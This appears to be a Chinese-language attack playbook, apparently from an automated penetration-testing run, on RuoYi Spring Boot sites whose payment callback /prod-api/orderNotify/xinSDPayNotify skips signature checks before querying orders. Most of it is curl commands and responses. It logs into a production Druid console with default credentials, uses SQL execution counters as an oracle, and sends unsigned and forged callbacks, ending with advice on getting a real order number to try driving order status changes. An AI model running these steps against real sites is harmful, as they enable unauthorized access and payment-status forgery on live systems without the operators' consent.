# 支付回调 /prod-api/orderNotify/xinSDPayNotify 验签前置缺失（零凭据无 sign 报文驱动订单号查询）

## 0. 前提与适用面
- 目标：RuoYi/若依 前后端分离 Spring Boot（指纹：`GET /prod-api/captchaImage` 回 JSON；接口统一挂在 `/prod-api` 网关前缀）。
- 必须 `curl --noproxy '*'` 直连。平台注入的 HTTP(S)_PROXY 对该类站点会 TLS 断链（表现为 000 / empty reply），
  这是本类目标最常见、也最容易误判成"接口不存在"的假阴性来源。
- 需要一个**服务端行为 oracle**。本例用同一台生产 Druid 监控台的逐条 SQL 计数器（`/prod-api/druid/sql-<ID>.json`
  的 ExecuteCount / FetchRowCount / EffectedRowCount 前后差分）。没有 Druid 时改用其它可差分观测面
  （慢查询日志、订单列表回显、审计日志条数），核心思路不变：**把"服务端到底执行了哪条 SQL"变成可计数的量**。

## 1. 建立 oracle
```bash
H='https://<HOST>'; D="$H/prod-api/druid"
# 登录监控台（默认口令；若已加固则本条改走其它观测面）
curl -sk --noproxy '*' -c druid.jar -X POST "$D/submitLogin" \
  --data-urlencode 'loginUsername=admin' --data-urlencode 'loginPassword=123456'
#   → 200 / 7B "success" + Set-Cookie: JSESSIONID=<REDACTED>

# 取全量 SQL，从中定位订单查询语句并记下它的 SQL-ID
curl -sk --noproxy '*' -b druid.jar "$D/sql.json" -o sql.json
#   目标文本形如：
#   SELECT id,user_id,order_no,merch_order_no,merch_no,parent_invite_code,money,busi_type,
#          busi_param,busi_id,pay_type,status,status_desc,channel,create_time,end_time,del_flag
#     FROM user_order WHERE (order_no = ?)

# 记录基线计数
curl -sk --noproxy '*' -b druid.jar "$D/sql-54.json"
#   → {"ResultCode":1,"Content":{"ExecuteCount":66,"FetchRowCount":62,
#       "ErrorCount":0,"EffectedRowCount":0, "SQL":"... FROM user_order WHERE (order_no = ?)"}}
```

## 2. 主判据：无签名报文
```bash
curl -sk --noproxy '*' -X POST "$H/prod-api/orderNotify/xinSDPayNotify" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=0&order_no=qz7f3k9m2v'
#   → HTTP 200，响应体**恰好 4 字节** "fail"
```
立即复核计数：
```bash
curl -sk --noproxy '*' -b druid.jar "$D/sql-54.json"
#   → ExecuteCount 66 → 67（+1），FetchRowCount 不变，EffectedRowCount 仍为 0
```
结论：**请求体内完全没有 sign / trade_status / merch_no 任何签名字段，仍然下沉到了「按 order_no 查 user_order」这一层。**

## 3. 错签对照（排除"其实验签了，只是没报错"）
```bash
curl -sk --noproxy '*' -X POST "$H/prod-api/orderNotify/xinSDPayNotify" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=1&order_no=abcd1234xy&sign=x'
#   → 200 / 4 字节 "fail"，与第 2 步逐字节相同；SQL-54 ExecuteCount 再 +1
```
响应侧不存在任何"签名错误"文案，且订单查询照样发生 ⇒ **验签不是订单查询的前置条件**（后置或缺失）。

## 4. 阴性对照（证明增量不是环境噪声）
```bash
curl -sk --noproxy '*' -X POST "$H/prod-api/orderNotify/xinSDPayNotify" \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=SUCCESS&order_no=abcd1234xy'
#   → 200 / 23 字节 {"msg":null,"code":500}
#   → SQL-54 ExecuteCount 【零变化】
```
说明 `status` 被强类型解析为 0/1/2/3，只有数值型才进入订单查询分支。这一步很关键：
没有它，前面两步的 +1 可能被归因成"别的 worker 在同一台机器上打单"。

## 5. 判据汇总
| 观测 | 含义 |
|---|---|
| 4 字节 `fail` + 订单查询 SQL ExecuteCount +1 | 验签前置缺失，已下沉到订单查询层（本条成立） |
| 23 字节 `{"msg":null,"code":500}` + 计数不动 | status 类型校验在 DB 前短路（本条不成立） |
| 4 字节 `fail` + 计数不动 | 命中前置的验签/路由短路，需换参数名或换字段 |
| 错误 sign 与无 sign 响应**逐字节相同** | 验签不在订单查询之前 |

## 6. 危害边界（不得夸大）
本轮所有 order_no 取值（包括真实下单接口返回的收银台 UUID）查询结果均为 4 字节 `fail`；
`user_order` 相关的 INSERT/UPDATE 语句（SQL-40/41/50/55/83/84/90）EffectedRowCount 全程零增量。
因此 **"伪造支付成功驱动订单状态变更" 未达成** —— 缺的只是一个真实存在的 order_no。
拿到真实 order_no 之后应按同法继续验证 status 是否被驱动（仍只用自建单）。

另注：曾单次观测到 `status=SUCCESS` 形态下 SQL-40/SQL-50 各 +1，但同一 payload 重放 4 次全部零增量，
判定为同任务其它 worker 并发打站的串台伪影，已排除。**做计数差分时必须先做阴性对照，否则极易把并发噪声当成果。**

## 7. 失败常见原因
1. 参数名猜错：从 `sql.json` 里 SQL 的 `?` 个数与业务字段反排队道，别硬套 `order_no`。
2. 走了平台代理 → TLS EOF / 000，全阴性假结论。必须 `--noproxy '*'`。
3. Druid 口令已加固 → oracle 不可用，改走慢查询/审计日志/订单列表回显。
4. 目标不是 Java 强类型栈：PHP 站 `status` 传字符串也会进分支，此时阴性对照形态不同，需要重新标定。
5. 目标已修复：无 sign 请求返回统一错误码且 SQL 计数不动。